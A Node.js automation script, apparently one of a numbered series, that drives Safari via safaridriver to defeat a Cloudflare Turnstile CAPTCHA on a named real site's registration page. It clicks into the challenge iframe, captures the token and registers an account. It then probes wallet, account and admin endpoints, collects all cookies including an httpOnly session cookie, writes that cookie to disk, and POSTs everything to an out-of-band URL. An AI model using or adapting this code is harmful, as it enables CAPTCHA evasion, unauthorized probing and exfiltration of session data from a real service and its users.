// R17 real Safari via safaridriver (WebDriver) - can click inside cross-origin iframes with Actions API
import { spawn, execFileSync } from 'child_process';
import fs from 'fs';

const variant = process.argv[2] || 'safari-safaridriver';
const MODE = process.env.MODE || (variant.includes('testkeys') ? 'testkeys' : variant.includes('control') ? 'control' : 'register');
const TARGET_URL = process.env.TARGET_URL || 'https://bitgolder.com/register';
const OOB = process.env.OOB_URL || '';
const EMAIL = process.env.TEST_EMAIL || 'maris.saalda0+r17sd@gmail.com';
const PASSWORD = process.env.TEST_PASSWORD || 'Rv7!qM2#xZ9pL4wT';
const NAME = process.env.TEST_NAME || 'James Carter';
const WAIT_MS = parseInt(process.env.WAIT_MS || (MODE === 'register' ? '130000' : MODE === 'testkeys' ? '45000' : '80000'), 10);
const PORT = parseInt(process.env.SAFARIDRIVER_PORT || '4444', 10);
const BASE = 'http://127.0.0.1:' + PORT;
const t0 = Date.now();
const sleep = ms => new Promise(r => setTimeout(r, ms));

const diag = { variant, mode: MODE, ua: null, webdriver: null, clicks: [], widget: null, token: null, token_len: 0, token_src: null,
  status: null, body: null, via: null, me: null, wallet: null, account_rsc: null, admin_rsc: null, cookies: [], ts: null, elapsed_ms: 0, wdlog: [] };

function run(cmd, args) { try { return execFileSync(cmd, args, { encoding: 'utf8', timeout: 30000, stdio: ['ignore', 'pipe', 'pipe'] }).trim(); } catch (e) { return 'ERR:' + String(e.stderr || e.message).slice(0, 300); } }

async function wd(method, path, body) {
  const r = await fetch(BASE + path, { method, headers: { 'content-type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) });
  const t = await r.text(); let j = null; try { j = JSON.parse(t); } catch (e) {}
  if (!r.ok && j && j.value && j.value.error) throw new Error(method + ' ' + path + ' ' + r.status + ' ' + j.value.error + ' ' + (j.value.message || ''));
  if (!r.ok) throw new Error(method + ' ' + path + ' ' + r.status + ' ' + t.slice(0, 200));
  return j;
}

const STATE_JS = `var i=document.querySelector('input[name="cf-turnstile-response"]');var r=null;try{r=(window.turnstile&&window.turnstile.getResponse)?window.turnstile.getResponse():null}catch(e){}var frames=[].map.call(document.querySelectorAll('iframe'),function(f){var b=f.getBoundingClientRect();return{src:(f.src||'').slice(0,140),w:Math.round(b.width),h:Math.round(b.height),x:Math.round(b.x+b.width/2),y:Math.round(b.y+b.height/2)}});return {v:i?i.value:null,r:r,n:frames.length,frames:frames,txt:document.body?document.body.innerText.slice(0,800):'',ua:navigator.userAgent,wd:navigator.webdriver,hasTS:typeof window.turnstile,title:document.title,url:location.href,rs:document.readyState,res:window.__res||null,extra:window.__extra||null};`;

async function sendOOB(force) {
  if (!OOB) return; if (!force && !diag.token) return;
  diag.ts = new Date().toISOString(); diag.elapsed_ms = Date.now() - t0;
  try { const r = await fetch(OOB, { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify(diag) }); console.log('OOB status', r.status); } catch (e) { console.log('OOB err', e.message); }
}

let sd = null;
async function main() {
  const en = run('sudo', ['-n', 'safaridriver', '--enable']);
  console.log('ENABLE ' + en);
  run('killall', ['Safari']);
  sd = spawn('safaridriver', ['-p', String(PORT)], { stdio: ['ignore', 'pipe', 'pipe'] });
  sd.stdout.on('data', d => { if (diag.wdlog.length < 20) diag.wdlog.push('sd-out:' + String(d).slice(0, 150)); });
  sd.stderr.on('data', d => { if (diag.wdlog.length < 20) diag.wdlog.push('sd-err:' + String(d).slice(0, 150)); });
  await sleep(2500);
  let status;
  try { status = await wd('GET', '/status'); } catch (e) { console.log('STATUS ERR ' + e.message); }
  console.log('WD_STATUS ' + JSON.stringify(status).slice(0, 300));
  const s = await wd('POST', '/session', { capabilities: { alwaysMatch: { browserName: 'safari' } } });
  const sid = s.sessionId || (s.value && s.value.sessionId);
  console.log('SESSION ' + sid);
  const ex = async (script, args) => (await wd('POST', `/session/${sid}/execute/sync`, { script, args: args || [] })).value;
  const nav = async (u) => wd('POST', `/session/${sid}/url`, { url: u });
  await nav(TARGET_URL);
  console.log('NAVIGATED');

  let token = null, last = null, clicks = 0, executed = false;
  const start = Date.now();
  let readyLogged = false;
  while (Date.now() - start < WAIT_MS) {
    try { last = await ex(STATE_JS); } catch (e) { diag.wdlog.push('state-err:' + e.message.slice(0, 120)); await sleep(2000); continue; }
    if (last && !readyLogged && last.url && last.url.includes(new URL(TARGET_URL).hostname) && last.rs !== 'loading') { readyLogged = true; diag.ua = last.ua; diag.webdriver = last.wd; console.log('READY ' + JSON.stringify({ url: last.url, ua: last.ua, wd: last.wd, hasTS: last.hasTS })); }
    if (last) diag.widget = { vlen: last.v ? last.v.length : 0, rlen: last.r ? last.r.length : 0, n: last.n, frames: last.frames, hasTS: last.hasTS, txt: last.txt, res: last.res, extra: last.extra };
    if (last && last.v && last.v.length > 20) { token = last.v; diag.token_src = 'input.value'; break; }
    if (last && last.r && last.r.length > 20) { token = last.r; diag.token_src = 'turnstile.getResponse'; break; }
    const el = Date.now() - start;
    if (el > 6000 && !executed) {
      executed = true;
      try { const r = await ex(`try{if(window.turnstile&&window.turnstile.execute){window.turnstile.execute();return 'executed'}return 'no-execute'}catch(e){return 'execute-err:'+e.message}`); diag.clicks.push('execute@' + el + ':' + r); } catch (e) {}
    }
    if (el > 5000 && clicks < 8 && (el % 6000) < 1800 && last && last.frames) {
      // click each CF iframe center via Actions
      const fr = (last.frames || []).find(f => f.src.includes('challenges.cloudflare.com')) || null;
      let pt = fr ? { x: fr.x, y: fr.y } : null;
      if (!pt) { try { pt = await ex(`var e=document.querySelector('.cf-turnstile');if(!e)return null;var b=e.getBoundingClientRect();return {x:Math.round(b.x+Math.min(30,b.width/2)),y:Math.round(b.y+b.height/2)}`); } catch (e) {} }
      if (pt && pt.x !== undefined) {
        try {
          await wd('POST', `/session/${sid}/actions`, { actions: [{ type: 'pointer', id: 'mouse1', parameters: { pointerType: 'mouse' }, actions: [
            { type: 'pointerMove', duration: 120, x: Math.max(0, Math.round(pt.x)), y: Math.max(0, Math.round(pt.y)), origin: 'viewport' },
            { type: 'pointerDown', button: 0 }, { type: 'pause', duration: 60 }, { type: 'pointerUp', button: 0 }] }] });
          clicks++; diag.clicks.push('wd-click@' + el + ' ' + Math.round(pt.x) + ',' + Math.round(pt.y));
        } catch (e) { diag.clicks.push('wd-clickerr@' + el + ':' + String(e.message).slice(0, 100)); }
      }
    }
    await sleep(2000);
  }
  if (!last) last = {};
  if (MODE === 'testkeys') diag.extra_res = last.res || null;
  if (MODE === 'render') diag.extra_res = last.extra || null;

  if (token && MODE === 'register') {
    diag.token = token; diag.token_len = token.length;
    console.log('GOT TOKEN len=' + token.length + ' src=' + diag.token_src);
    const regBody = { name: NAME, email: EMAIL, password: PASSWORD, turnstile: token };
    let reg = null;
    try {
      reg = await ex(`return fetch('/api/auth/register',{method:'POST',headers:{'content-type':'application/json','accept':'application/json'},body:arguments[0],credentials:'include'}).then(function(r){return r.text().then(function(t){return {status:r.status,body:t.slice(0,4000),via:'page-fetch-safaridriver'}})})`, [JSON.stringify(regBody)]);
    } catch (e) { reg = { status: null, body: 'ERR ' + e.message }; }
    diag.status = reg.status; diag.body = reg.body; diag.via = reg.via;
    console.log('REGISTER ' + JSON.stringify({ status: reg.status, body: String(reg.body).slice(0, 600), via: reg.via }));
    await sleep(1200);
    const f = async (u) => { try { return await ex(`return fetch(arguments[0],{credentials:'include',headers:{'RSC':'1'}}).then(function(r){return r.text().then(function(t){return {status:r.status,ct:r.headers.get('content-type'),body:t.slice(0,2500)}})})`, [u]); } catch (e) { return { err: String(e) }; } };
    diag.me = await f('/api/auth/me');
    diag.wallet = await f('/api/wallet/me');
    diag.account_rsc = await f('/account?_rsc=r17' + Date.now());
    diag.admin_rsc = await f('/admin?_rsc=r17' + Date.now());
    console.log('ME ' + JSON.stringify(diag.me).slice(0, 700));
    console.log('WALLET ' + JSON.stringify(diag.wallet).slice(0, 700));
  } else if (token && (MODE === 'control' || MODE === 'testkeys')) { diag.token = token; diag.token_len = token.length; console.log('GOT TOKEN(' + MODE + ') len=' + token.length); }

  try { const ck = await wd('GET', `/session/${sid}/cookie`); diag.cookies = (ck.value || []).map(c => ({ name: c.name, value: c.value, domain: c.domain, path: c.path, httpOnly: c.httpOnly, secure: c.secure, expiry: c.expiry })); } catch (e) { diag.wdlog.push('cookie-err:' + e.message.slice(0, 120)); }
  const av = (diag.cookies || []).find(c => c.name === 'av_session' && c.value);
  if (av) { console.log('AV_SESSION_FOUND len=' + av.value.length); try { fs.writeFileSync('/tmp/r17_av_session.txt', av.value); } catch (e) {} }
  console.log('SUMMARY ' + JSON.stringify({ variant, mode: MODE, hasToken: !!token, token_len: diag.token_len, status: diag.status, body: diag.body ? String(diag.body).slice(0, 260) : null, cookieNames: diag.cookies.map(c => c.name + (c.httpOnly ? '(H)' : '')), av_len: av ? av.value.length : 0, clicks: diag.clicks, res: diag.extra_res || null, widget: diag.widget ? { vlen: diag.widget.vlen, rlen: diag.widget.rlen, n: diag.widget.n, hasTS: diag.widget.hasTS } : null, wd: diag.webdriver, wdlog: diag.wdlog.slice(0, 6) }));
  try { await wd('DELETE', `/session/${sid}`); } catch (e) {}
}

main().catch(e => { diag.fatal = String(e && e.stack || e).slice(0, 1500); console.log('FATAL ' + diag.fatal); })
  .finally(async () => { await sendOOB(); try { if (sd) sd.kill('SIGKILL'); } catch (e) {} process.exit(0); });
